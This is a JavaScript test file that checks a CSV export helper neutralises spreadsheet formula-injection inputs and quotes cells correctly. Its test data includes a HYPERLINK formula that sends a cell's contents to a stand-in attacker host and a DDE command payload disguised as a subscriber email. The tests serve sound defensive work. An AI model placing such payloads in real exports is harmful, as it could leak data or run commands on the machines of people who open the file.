import { describe, it, expect } from 'vitest';
import { csvCell, toCsv } from '../lib/csv';

describe('csvCell: spreadsheet formula injection', () => {
  it.each([
    '=1+1',
    '+8801712345678',
    '-2+3',
    '@SUM(A1:A9)',
    '=HYPERLINK("https://evil.example/?"&A2,"click")',
    '\t=1',
    '\r=1',
    '  =1+1',
    ' =1+1',
    '＝1+1',
  ])('neutralises %j with a leading apostrophe', value => {
    expect(csvCell(value)).toBe(`"'${value.replace(/"/g, '""')}"`);
  });

  it.each(['রহিম উদ্দিন', 'a=b', 'someone@example.com', '01712345678', 'Dhaka, Mirpur-10', ''])(
    'leaves ordinary text unchanged: %j',
    value => {
      expect(csvCell(value)).toBe(`"${value.replace(/"/g, '""')}"`);
    },
  );

  it('quotes commas, doubles quotes and keeps newlines inside the cell', () => {
    expect(csvCell('a, "b"\nc')).toBe('"a, ""b""\nc"');
  });

  it('renders null and undefined as empty cells', () => {
    expect(csvCell(null)).toBe('""');
    expect(csvCell(undefined)).toBe('""');
  });
});

describe('toCsv', () => {
  it('starts with a UTF-8 BOM and uses CRLF rows', () => {
    const csv = toCsv(['Email', 'Date'], [['x@example.com', '2026-09-14']]);
    expect(csv.charCodeAt(0)).toBe(0xfeff);
    expect(csv.slice(1)).toBe('"Email","Date"\r\n"x@example.com","2026-09-14"\r\n');
  });

  it('neutralises a hostile subscriber email', () => {
    const csv = toCsv(['Email'], [['=cmd|\' /C calc\'!A0@x.com']]);
    expect(csv).toContain(`"'=cmd|' /C calc'!A0@x.com"`);
  });
});
